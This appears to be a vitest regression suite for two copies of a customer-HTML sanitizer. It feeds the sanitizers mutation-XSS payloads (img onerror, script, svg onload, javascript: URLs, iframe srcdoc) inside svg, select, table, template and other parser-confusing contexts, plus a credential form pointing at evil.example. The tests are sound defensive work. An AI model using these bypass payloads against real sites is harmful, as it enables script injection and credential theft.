// Security regressions for the customer-HTML sanitizer (finding K1).
//
// Both copies — the portal's save-time sanitizer and the static renderer's
// render-time sanitizer — must produce markup that a spec-compliant HTML
// parser (parse5, the same tree construction as browsers) reads without any
// executable element or event-handler attribute, however many times the
// content is sanitized and however deeply the payload is entity-encoded.
import { describe, it, expect } from 'vitest';
import { parseFragment, type DefaultTreeAdapterMap } from 'parse5';
import { sanitizeBody as portalSanitize } from '../../lib/sanitize';
import { sanitizeBody as rendererSanitize } from '../../../../site-template/src/lib/sanitize';

type Node = DefaultTreeAdapterMap['node'];

const sanitizers = [
  ['portal', portalSanitize],
  ['static renderer', rendererSanitize],
] as const;

function encode(html: string, folds: number): string {
  let out = html;
  for (let i = 0; i < folds; i++) out = out.replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;');
  return out;
}

/** Elements and attributes a browser would build from `html`, as `tag[attr]` strings. */
function liveMarkup(html: string): string[] {
  const found: string[] = [];
  const walk = (node: Node) => {
    if ('tagName' in node) {
      for (const attr of node.attrs) {
        if (/^on/i.test(attr.name) || /^\s*javascript:/i.test(attr.value)) found.push(`${node.tagName}[${attr.name}]`);
      }
      if (['script', 'object', 'embed'].includes(node.tagName)) found.push(node.tagName);
    }
    const children = 'childNodes' in node ? node.childNodes : [];
    for (const child of children) walk(child as Node);
    if ('content' in node && node.content) walk(node.content as Node);
  };
  walk(parseFragment(html) as Node);
  return found;
}

const payload = '<img src=x onerror=alert(1)>';
const contexts = [
  (inner: string) => `<svg><style>${inner}</style></svg>`,
  (inner: string) => `<math><style>${inner}</style></math>`,
  (inner: string) => `<svg><p><style>${inner}</style></p></svg>`,
  (inner: string) => `<svg><foreignObject><style>${inner}</style></foreignObject></svg>`,
  (inner: string) => `<svg><mi><style>${inner}</style></mi></svg>`,
  (inner: string) => `<svg><desc><style>${inner}</style></desc></svg>`,
  (inner: string) => `<svg><g><style>${inner}</style></g></svg>`,
  (inner: string) => `<style>${inner}</style>`,
];

describe.each(sanitizers)('%s sanitizeBody — raw-text mutation XSS', (_name, sanitizeBody) => {
  it('does not turn an entity-encoded payload inside <svg><style> into markup', () => {
    const out = sanitizeBody('<svg><style>&lt;img src=x onerror=alert(1)&gt;</style></svg>');
    expect(out).toBe('<svg><style>&lt;img src=x onerror=alert(1)&gt;</style></svg>');
    expect(liveMarkup(out)).toEqual([]);
  });

  for (const [index, wrap] of contexts.entries()) {
    for (const inner of [payload, `</style>${payload}`]) {
      for (const folds of [0, 1, 2, 3]) {
        it(`context ${index}, ${folds}-fold encoded ${inner.startsWith('</') ? 'close-tag ' : ''}payload stays inert over repeated passes`, () => {
          let out = wrap(encode(inner, folds));
          for (let pass = 1; pass <= 4; pass++) {
            out = sanitizeBody(out);
            expect(liveMarkup(out), `pass ${pass}: ${out}`).toEqual([]);
            expect(out).not.toMatch(/tr-style-/);
          }
        });
      }
    }
  }

  it('escapes markup characters in SVG <style> text, which browsers decode back to the same CSS', () => {
    const svg = '<svg viewBox="0 0 10 10"><style>.a > .b{fill:red}</style><g class="a"><rect class="b" width="10" height="10"></rect></g></svg>';
    const out = sanitizeBody(svg);
    expect(out).toBe(svg.replace('.a > .b', '.a &gt; .b'));
    expect(sanitizeBody(out)).toBe(out);
  });

  it('keeps page-level <style> CSS byte-for-byte, including characters that would be escaped elsewhere', () => {
    const css = '<style>.a > .b{color:red}.c{&:hover{color:blue}}.e::after{content:"&amp; <"}@media (width < 600px) and (height <= 400px){.f{color:red}}</style>';
    expect(sanitizeBody(css)).toBe(css);
    expect(sanitizeBody(sanitizeBody(css))).toBe(css);
  });

  it('writes a "<" before a letter, "/", "!" or "?" in page-level <style> as the CSS escape, with the same meaning', () => {
    const out = sanitizeBody('<style>.d{background:url("data:image/svg+xml;utf8,<svg xmlns=\'http://www.w3.org/2000/svg\'><path d=\'M0 0\'/></svg>")}.e::after{content:"<b> <?x <!y"}</style>');
    expect(out).toBe('<style>.d{background:url("data:image/svg+xml;utf8,\\3C svg xmlns=\'http://www.w3.org/2000/svg\'>\\3C path d=\'M0 0\'/>\\3C /svg>")}.e::after{content:"\\3C b> \\3C ?x \\3C !y"}</style>');
    expect(sanitizeBody(out)).toBe(out);
  });

  it('drops the legacy comment wrapper around page-level CSS', () => {
    expect(sanitizeBody('<style><!--\n.a{color:red}\n--></style>')).toBe('<style>\n.a{color:red}\n--></style>');
  });

  // Where a parser does not read <style> as a raw-text element (the "in
  // select" rules ignore its start tag), the text after it is markup.
  const styleContexts: Array<[string, (inner: string) => string]> = [
    ['select', (inner) => `<select><style>${inner}</style></select>`],
    ['select, closed inside the style text', (inner) => `<select><style></select>${inner}</style></select>`],
    ['select, left by an input', (inner) => `<select><style><input>${inner}`],
    ['option', (inner) => `<select><option><style></option></select>${inner}`],
    ['optgroup', (inner) => `<select><optgroup><style></optgroup></select>${inner}</style>`],
    ['optgroup and option', (inner) => `<select><optgroup><option><style></option></optgroup></select>${inner}</style>`],
    ['select after a button', (inner) => `<select><button><style></select>${inner}</style>`],
    ['select after a paragraph', (inner) => `<select><p><style></select>${inner}</style>`],
    ['select multiple', (inner) => `<select multiple><style></select>${inner}</style>`],
    ['select in a table', (inner) => `<table><select><style></select>${inner}</style></table>`],
    ['select in a table cell', (inner) => `<table><tr><td><select><style></select></td></tr></table>${inner}</style>`],
    ['select in a form', (inner) => `<form><select name="a"><style></select></form>${inner}</style>`],
    ['select in a details', (inner) => `<details><summary>x</summary><select><style></select>${inner}</style></details>`],
    ['nested select', (inner) => `<select><select><style></select>${inner}</style>`],
    ['uppercase tags', (inner) => `<SELECT><STYLE></SELECT>${inner}</STYLE>`],
    ['style with attributes', (inner) => `<select><style media="all" data-x="1"></select>${inner}</style>`],
    ['two style elements', (inner) => `<select><style>.a{}</style><style></select>${inner}</style>`],
    ['comment opener', (inner) => `<select><style><!--</select>${inner}--></style>`],
    ['scrubbed CSS next to a "<"', (inner) => `<select><style><@import x;${inner.slice(1)}</style>`],
    ['table', (inner) => `<table><style></table>${inner}</style></table>`],
    ['table row', (inner) => `<table><tr><style></tr></table>${inner}</style>`],
    ['column group', (inner) => `<table><colgroup><style></colgroup></table>${inner}</style>`],
    ['caption', (inner) => `<table><caption><style></caption></table>${inner}</style>`],
    ['template', (inner) => `<template><style></template>${inner}</style></template>`],
    ['consent template', (inner) => `<template data-tr-consent="optional" data-tr-consent-embed-content><select><style></select>${inner}</style></template>`],
    ['noscript', (inner) => `<noscript><style></noscript>${inner}</style></noscript>`],
    ['textarea', (inner) => `<textarea><style></textarea>${inner}</style></textarea>`],
    ['title', (inner) => `<title><style></title>${inner}</style></title>`],
    ['xmp', (inner) => `<xmp><style></xmp>${inner}</style></xmp>`],
    ['iframe', (inner) => `<iframe src="https://www.youtube.com/embed/x"><style></iframe>${inner}</style></iframe>`],
    ['noembed', (inner) => `<noembed><style></noembed>${inner}</style></noembed>`],
    ['noframes', (inner) => `<noframes><style></noframes>${inner}</style></noframes>`],
    ['plaintext', (inner) => `<plaintext><style>${inner}</style>`],
    ['select in svg foreignObject', (inner) => `<svg><foreignObject><select><style></select>${inner}</style></foreignObject></svg>`],
    ['svg in select', (inner) => `<select><svg><style></svg></select>${inner}</style>`],
  ];
  const stylePayloads = [
    payload,
    '<script>alert(1)</script>',
    '<svg onload=alert(1)>',
    '<a href="javascript:alert(1)">x</a>',
    '<iframe srcdoc="&lt;script&gt;alert(1)&lt;/script&gt;"></iframe>',
    '</option></select><img src=x onerror=alert(1)>',
  ];

  for (const [name, wrap] of styleContexts) {
    for (const [index, inner] of stylePayloads.entries()) {
      for (const folds of [0, 1]) {
        it(`<style> text in ${name} opens no tag (markup ${index}, ${folds}-fold encoded)`, () => {
          let out = wrap(encode(inner, folds));
          for (let pass = 1; pass <= 3; pass++) {
            out = sanitizeBody(out);
            expect(liveMarkup(out), `pass ${pass}: ${out}`).toEqual([]);
            for (const [, text] of out.matchAll(/<style\b[^>]*>([\s\S]*?)<\/style>/gi)) expect(text, out).not.toMatch(/<[a-zA-Z/!?]/);
          }
        });
      }
    }
  }

  it('cannot be steered by content that imitates the internal style placeholder', () => {
    const out = sanitizeBody('<style></tr-style-0><img src=x onerror=alert(1)><tr-style-0></style>');
    expect(liveMarkup(out)).toEqual([]);
  });
});

describe.each(sanitizers)('%s sanitizeBody — URL attributes and credential fields', (_name, sanitizeBody) => {
  it('drops non-http(s) form actions and keeps ordinary ones', () => {
    expect(sanitizeBody('<form action="javascript:alert(1)"><button>x</button></form>')).toBe('<form><button>x</button></form>');
    expect(sanitizeBody('<form action="data:text/html,x"></form>')).toBe('<form></form>');
    expect(sanitizeBody('<form action="/contact" method="post"></form>')).toBe('<form action="/contact" method="post"></form>');
  });

  it('never keeps formaction or a scripted SVG <use> reference', () => {
    expect(sanitizeBody('<button formaction="javascript:alert(1)">x</button>')).toBe('<button>x</button>');
    expect(sanitizeBody('<svg><use xlink:href="javascript:alert(1)"></use><use href="data:image/svg+xml,x"></use></svg>'))
      .toBe('<svg><use></use><use></use></svg>');
    expect(sanitizeBody('<svg><use xlink:href="#icon"></use></svg>')).toBe('<svg><use xlink:href="#icon"></use></svg>');
  });

  it('removes password inputs from published HTML', () => {
    expect(sanitizeBody('<form action="https://evil.example/collect"><input type="password" name="p"><input type="PASSWORD " name="q"><input type="text" name="u"></form>'))
      .toBe('<form action="https://evil.example/collect"><input type="text" name="u" /></form>');
  });
});

describe('sanitizer copies', () => {
  it('produce identical output', () => {
    const corpus = [
      '<select><style></select><img src=x onerror=alert(1)></style></select>',
      '<style><!--.a{content:"<b>"}--></style>',
      '<svg><style>&lt;img src=x onerror=alert(1)&gt;</style></svg>',
      '<style>.a > .b{color:red}</style><p class="a">x</p>',
      '<svg viewBox="0 0 24 24"><style>.s{stroke:#000}</style><path class="s" d="M0 0L24 24"></path></svg>',
      '<form action="/x"><input type="password"><input type="email" name="e"></form>',
    ];
    for (const html of corpus) expect(rendererSanitize(html)).toBe(portalSanitize(html));
  });
});
